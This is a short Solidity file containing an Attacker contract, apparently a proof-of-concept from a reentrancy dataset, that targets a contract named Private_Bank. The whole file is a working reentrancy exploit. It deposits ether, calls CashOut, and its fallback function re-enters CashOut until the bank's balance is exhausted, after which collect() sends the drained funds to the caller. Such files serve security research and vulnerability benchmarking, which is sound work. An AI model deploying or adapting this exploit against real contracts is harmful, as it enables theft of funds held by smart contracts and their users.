pragma solidity ^0.4.24;
import "../dataset/reentrancy/0xb5e1b1ee15c6fa0e48fce100125569d430f1bd12.sol";

contract Attacker {
    Private_Bank public bank;
    uint public amount;

    function Attacker(address _bank) public {
        bank = Private_Bank(_bank);
    }

    function attack() public payable {
        amount = msg.value;
        bank.Deposit.value(msg.value)();
        bank.CashOut(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(bank).balance >= amount) {
            bank.CashOut(amount);
        }
    }
}
